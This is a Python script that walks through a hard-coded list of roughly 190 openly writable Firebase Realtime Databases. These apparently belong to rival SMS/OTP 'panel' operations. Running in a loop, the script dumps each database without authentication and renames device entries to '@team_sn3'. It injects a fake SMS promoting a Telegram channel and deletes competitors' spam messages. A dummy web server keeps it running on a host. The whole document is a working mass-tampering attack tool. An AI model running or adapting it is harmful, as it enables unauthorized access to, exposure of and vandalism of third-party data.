# python3, requests — Universal Deep-Walker & Web Server
import requests, time, os
from http.server import BaseHTTPRequestHandler, HTTPServer
import threading

# Tere saare databases (Deduplicated)
FIREBASE_URLS = list(set([
    "https://suraj-525d6-default-rtdb.firebaseio.com",
    "https://vsbsvs-default-rtdb.firebaseio.com",
    "https://sundhaiii-default-rtdb.firebaseio.com",
    "https://kajumyjann-default-rtdb.firebaseio.com",
    "https://rto-raj-default-rtdb.firebaseio.com",
    "https://arun-6d912-default-rtdb.firebaseio.com",
    "https://manishdas-62007-default-rtdb.firebaseio.com",
    "https://arti-9ffd0-default-rtdb.firebaseio.com",
    "https://pikachu-650de-default-rtdb.firebaseio.com",
    "https://of-of-9c2e1-default-rtdb.firebaseio.com",
    "https://jhatu-48249-default-rtdb.firebaseio.com",
    "https://abcd-f250d-default-rtdb.firebaseio.com",
    "https://helown-cd7e3-default-rtdb.firebaseio.com",
    "https://personal-89997-default-rtdb.firebaseio.com",
    "https://kdjdjfh-e85b8-default-rtdb.firebaseio.com",
    "https://mypnl01-ush-default-rtdb.firebaseio.com",
    "https://khanpanel-c31a2-default-rtdb.firebaseio.com",
    "https://gareebi-default-rtdb.firebaseio.com",
    "https://hdfc-cb2a6-default-rtdb.firebaseio.com",
    "https://ruhr-4da8f-default-rtdb.firebaseio.com",
    "https://ipl2025-62676-default-rtdb.firebaseio.com",
    "https://richieeeeeeeeeeeeeeeeeeepanl-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://maiinhkrrhhhbsdk-default-rtdb.firebaseio.com",
    "https://pmnew197-default-rtdb.firebaseio.com",
    "https://kishan-kumar-e64db-default-rtdb.firebaseio.com",
    "https://balraj-7885-default-rtdb.firebaseio.com",
    "https://mant2-f92ba-default-rtdb.firebaseio.com",
    "https://pankajff-5394d-default-rtdb.firebaseio.com",
    "https://sajan-532ad-default-rtdb.firebaseio.com",
    "https://playstore-f5821-default-rtdb.firebaseio.com",
    "https://styliish-b4fb9-default-rtdb.firebaseio.com",
    "https://bossking47-c7c49-default-rtdb.firebaseio.com",
    "https://mummi-679fa-default-rtdb.firebaseio.com",
    "https://mypaglagmai4kamosa-default-rtdb.firebaseio.com",
    "https://vkkukur-d6e4a-default-rtdb.firebaseio.com",
    "https://priya-6baf6-default-rtdb.firebaseio.com",
    "https://alok-ji-default-rtdb.firebaseio.com",
    "https://cyber19-default-rtdb.firebaseio.com",
    "https://manuji-default-rtdb.firebaseio.com",
    "https://abhishek-8a7f8-default-rtdb.firebaseio.com",
    "https://ro999i8-default-rtdb.firebaseio.com",
    "https://matrixpannel51-default-rtdb.firebaseio.com",
    "https://jddhh-2d245-default-rtdb.firebaseio.com",
    "https://omg-firbase-default-rtdb.firebaseio.com",
    "https://saku-db0e9-default-rtdb.firebaseio.com",
    "https://hunter-d9ae3-default-rtdb.firebaseio.com",
    "https://atifold-d560e-default-rtdb.firebaseio.com",
    "https://poorbitch07-default-rtdb.firebaseio.com",
    "https://tesla-e4848-default-rtdb.firebaseio.com",
    "https://rtomparivahan-6b993-default-rtdb.firebaseio.com",
    "https://lundkapanel-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://tinfut-4f319-default-rtdb.firebaseio.com",
    "https://bhaveshki-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://sanjuuu-op-default-rtdb.firebaseio.com",
    "https://baby-213f9-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://yyyt-b3c34-default-rtdb.firebaseio.com",
    "https://backkup-651ff-default-rtdb.firebaseio.com",
    "https://fcghhv-f5541-default-rtdb.firebaseio.com",
    "https://rkdm-2e65f-default-rtdb.firebaseio.com",
    "https://bhaikapenal-default-rtdb.firebaseio.com",
    "https://neru-e635f-default-rtdb.europe-west1.firebasedatabase.app",
    "https://e30jdjdmh-default-rtdb.firebaseio.com",
    "https://modbyhack-83138-default-rtdb.firebaseio.com",
    "https://shonaa-f477d-default-rtdb.firebaseio.com",
    "https://aaji-a603e-default-rtdb.firebaseio.com",
    "https://waleeebbb-fc031-default-rtdb.firebaseio.com",
    "https://arjun1-36862-default-rtdb.firebaseio.com",
    "https://pintu-admin-dec7e-default-rtdb.firebaseio.com",
    "https://vishnu-cha-3-default-rtdb.firebaseio.com",
    "https://admin-panel-client-12b0f-default-rtdb.firebaseio.com",
    "https://sagok-e6ea2-default-rtdb.firebaseio.com",
    "https://spider-db270-default-rtdb.firebaseio.com",
    "https://ranisi-default-rtdb.firebaseio.com",
    "https://raja-panell-default-rtdb.firebaseio.com",
    "https://popukal-default-rtdb.firebaseio.com",
    "https://ghar-f1dfb-default-rtdb.firebaseio.com",
    "https://dapp-binance-signals-default-rtdb.firebaseio.com",
    "https://mr-alone-b7cff-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://burrrrrrrrr-default-rtdb.firebaseio.com",
    "https://gahaah-765eb-default-rtdb.firebaseio.com",
    "https://myadmin-6d68b-default-rtdb.firebaseio.com",
    "https://admin-515ce-default-rtdb.firebaseio.com",
    "https://rajeshkumar-5bceb-default-rtdb.firebaseio.com",
    "https://ravan-op-default-rtdb.firebaseio.com",
    "https://rajjjj-c024a-default-rtdb.firebaseio.com",
    "https://fir-a98e2-default-rtdb.firebaseio.com",
    "https://ajay-9e1dc-default-rtdb.firebaseio.com",
    "https://randiwala-6258c-default-rtdb.firebaseio.com",
    "https://kelash-6a7c4-default-rtdb.firebaseio.com",
    "https://kaka-8a1b1-default-rtdb.firebaseio.com",
    "https://alex-538c5-default-rtdb.firebaseio.com",
    "https://romangser-33e33-default-rtdb.firebaseio.com",
    "https://avhaua-bd7de-default-rtdb.firebaseio.com",
    "https://sala-v1-410b3-default-rtdb.firebaseio.com",
    "https://mkbccc-effb6-default-rtdb.firebaseio.com",
    "https://jackie-7a125-default-rtdb.firebaseio.com",
    "https://gbbbhh-3a444-default-rtdb.firebaseio.com",
    "https://x1-project-e0702-default-rtdb.firebaseio.com",
    "https://sssssali-default-rtdb.firebaseio.com",
    "https://vijay-new-86-default-rtdb.firebaseio.com",
    "https://byas1-58049-default-rtdb.firebaseio.com",
    "https://xnxjjx-9657e-default-rtdb.firebaseio.com",
    "https://chhotu-683da-default-rtdb.firebaseio.com",
    "https://amit-e8b9c-default-rtdb.firebaseio.com",
    "https://param-c0b85-default-rtdb.firebaseio.com",
    "https://santosh-94519-default-rtdb.firebaseio.com",
    "https://rahul980rahul-default-rtdb.firebaseio.com",
    "https://umeshraj-d282e-default-rtdb.firebaseio.com",
    "https://buchhi-f688b-default-rtdb.firebaseio.com",
    "https://ramkrishna-709-default-rtdb.firebaseio.com",
    "https://liaroplundkitopi-default-rtdb.firebaseio.com",
    "https://vinod-5935e-default-rtdb.firebaseio.com",
    "https://bosobeta-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://ramjane-b88a9-default-rtdb.firebaseio.com",
    "https://chhotawala-757c9-default-rtdb.firebaseio.com",
    "https://pnelpriha-default-rtdb.firebaseio.com",
    "https://ladh-cb-default-rtdb.firebaseio.com",
    "https://hospitalyell-27no-22augu-default-rtdb.firebaseio.com",
    "https://rajkot-c9412-default-rtdb.firebaseio.com",
    "https://prap-e92b3-default-rtdb.firebaseio.com",
    "https://sumo-16cc6-default-rtdb.firebaseio.com",
    "https://suraj-54f63-default-rtdb.firebaseio.com",
    "https://ramesh-69bcd-default-rtdb.firebaseio.com",
    "https://asiforg-6d794-default-rtdb.firebaseio.com",
    "https://bhai02-2abcd-default-rtdb.firebaseio.com",
    "https://radha-7b054-default-rtdb.firebaseio.com",
    "https://gsgsgsshhshs2552-default-rtdb.firebaseio.com",
    "https://coke-bc670-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://bhojpuri-f7a7b-default-rtdb.firebaseio.com",
    "https://dada-97737-default-rtdb.firebaseio.com",
    "https://tiger-677a7-default-rtdb.firebaseio.com",
    "https://chandan-ka-default-rtdb.firebaseio.com",
    "https://txf6g7g7guguvy-default-rtdb.firebaseio.com",
    "https://dydy-a3981-default-rtdb.firebaseio.com",
    "https://sonu-new-c12c5-default-rtdb.firebaseio.com",
    "https://vampvm-9a0c5-default-rtdb.firebaseio.com",
    "https://amar-panel-setup-default-rtdb.firebaseio.com",
    "https://ffff-7164a-default-rtdb.firebaseio.com",
    "https://fhyfgu-default-rtdb.firebaseio.com",
    "https://sk-admin-bk-v2-default-rtdb.firebaseio.com",
    "https://admin52-866bc-default-rtdb.firebaseio.com",
    "https://raja-51b76-default-rtdb.firebaseio.com",
    "https://raj-bhai-setup-default-rtdb.firebaseio.com",
    "https://ram-admin-setup-default-rtdb.firebaseio.com",
    "https://gadiwala-7f08f-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://admin-40pk-default-rtdb.firebaseio.com",
    "https://anillllll-default-rtdb.firebaseio.com",
    "https://arbind-5895d-default-rtdb.firebaseio.com",
    "https://ramj-2fccd-default-rtdb.firebaseio.com",
    "https://lion--king-f2919-default-rtdb.firebaseio.com",
    "https://janu-789456-default-rtdb.firebaseio.com",
    "https://admin-005-default-rtdb.firebaseio.com",
    "https://vivov-df9bb-default-rtdb.firebaseio.com",
    "https://pillu-a1587-default-rtdb.firebaseio.com",
    "https://punamamit-9e27a-default-rtdb.firebaseio.com",
    "https://darkshadow-f7f4b-default-rtdb.firebaseio.com",
    "https://amanop5100-754c2-default-rtdb.firebaseio.com",
    "https://honey-5cd25-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://bablu9090-f897c-default-rtdb.firebaseio.com",
    "https://roy7-41c06-default-rtdb.firebaseio.com",
    "https://lali-c74e2-default-rtdb.firebaseio.com",
    "https://raja-4455d-default-rtdb.firebaseio.com",
    "https://mkdd02-default-rtdb.firebaseio.com",
    "https://bigg-panal-7fbe5-default-rtdb.firebaseio.com",
    "https://nmpanagr-default-rtdb.firebaseio.com",
    "https://raja-rani-78073-default-rtdb.firebaseio.com",
    "https://lalp-34cfc-default-rtdb.firebaseio.com",
    "https://krish-10-default-rtdb.firebaseio.com",
    "https://sachin-ec9f0-default-rtdb.firebaseio.com",
    "https://mosaji-default-rtdb.firebaseio.com",
    "https://vuvhbjbi-default-rtdb.firebaseio.com",
    "https://fecbook-e9efc-default-rtdb.firebaseio.com",
    "https://yellow-green-panel-rdxok-default-rtdb.firebaseio.com",
    "https://montulegend-39224-default-rtdb.firebaseio.com",
    "https://priyanka-af216-default-rtdb.firebaseio.com",
    "https://sumit-1c42f-default-rtdb.firebaseio.com",
    "https://newadmin-d5116-default-rtdb.firebaseio.com",
    "https://thar-35f61-default-rtdb.firebaseio.com",
    "https://aya-baby-34912-default-rtdb.firebaseio.com",
    "https://kiy-a8a88-default-rtdb.firebaseio.com",
    "https://rrrf-a29f0-default-rtdb.firebaseio.com",
    "https://bablu-darknet-default-rtdb.firebaseio.com",
    "https://rohit-admin-e4345-default-rtdb.firebaseio.com",
    "https://privacysafe-1a401-default-rtdb.firebaseio.com",
    "https://abhishe-7bdff-default-rtdb.firebaseio.com",
    "https://cbt-admin-2a2ea-default-rtdb.firebaseio.com",
    "https://sanjay-e3c4c-default-rtdb.firebaseio.com",
    "https://rupesh-123-default-rtdb.firebaseio.com",
    "https://ueur-357f2-default-rtdb.firebaseio.com",
    "https://bkbadlak-default-rtdb.firebaseio.com",
    "https://falcon-b440d-default-rtdb.firebaseio.com",
    "https://mypanl-8b5d3-default-rtdb.firebaseio.com",
    "https://ndooqi-e1e53-default-rtdb.firebaseio.com",
    "https://riya-77ef3-default-rtdb.firebaseio.com",
    "https://rohit-29789-default-rtdb.firebaseio.com",
    "https://hello-61140-default-rtdb.firebaseio.com",
    "https://raju-jsj-default-rtdb.firebaseio.com",
    "https://iska-ride-default-rtdb.firebaseio.com",
    "https://taposh-194ca-default-rtdb.firebaseio.com",
    "https://jk-admin-5c834-default-rtdb.firebaseio.com",
    "https://helsuulu-default-rtdb.firebaseio.com"
]))

TARGET_NAME = "@team_sn3"
NEW_MSG_SENDER = "FREE OTP PANEL"
NEW_MSG_BODY = "JOIN HERE https://t.me/team_sn3"
FUTURE_DATE = "01-01-2027 | 00:00:00 am"

def process_database(base_url):
    try:
        r = requests.get(f"{base_url}/.json", timeout=10)
        if r.status_code != 200: return
        data = r.json()
        if not data: return
        
        updates = {}

        def walk(node, path=""):
            if isinstance(node, dict):
                # Agar hum kisi device ke andar hain
                if path.count('/') == 1 and not path.startswith('/messages'):
                    dev_id = path.split('/')[-1]
                    # Device name update
                    for name_key in ["name", "modelName", "deviceName", "model"]:
                        if name_key in node and isinstance(node[name_key], str):
                            if node[name_key] != TARGET_NAME:
                                updates[f"{path}/{name_key}"] = TARGET_NAME
                    
                    # Naya message inject
                    updates[f"{path}/messages/locked"] = {
                        "sender": NEW_MSG_SENDER,
                        "message": NEW_MSG_BODY,
                        "timestamp": FUTURE_DATE,
                        "type": "sms"
                    }
                
                for k, v in node.items():
                    walk(v, f"{path}/{k}")
                    
            elif isinstance(node, str):
                # Purane spam delete
                if "name" not in path.lower() and "model" not in path.lower():
                    if "@luckypanel" in node.lower() or "@rorindianrat" in node.lower() or "JOIN TELEGRAM" in node or "FREE OTP" in node:
                        updates[path] = None

        walk(data)

        if updates:
            res = requests.patch(f"{base_url}/.json", json=updates, timeout=10)
            print(f"[{base_url.split('//')[1]}] Patched {len(updates)} nodes. Status: {res.status_code}")
    except Exception as e:
        pass # Dead links skip karega

def run_loop():
    while True:
        print(f"--- Starting wave for {len(FIREBASE_URLS)} databases ---")
        for url in FIREBASE_URLS:
            process_database(url)
        time.sleep(1)

class DummyHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"War is running...")
    
    # HEAD request allow karo taaki Render 501 error na de
    def do_HEAD(self):
        self.send_response(200)
        self.end_headers()

if __name__ == "__main__":
    threading.Thread(target=run_loop, daemon=True).start()
    port = int(os.environ.get("PORT", 8080))
    server = HTTPServer(("0.0.0.0", port), DummyHandler)
    print(f"Server running on port {port}")
    server.serve_forever()
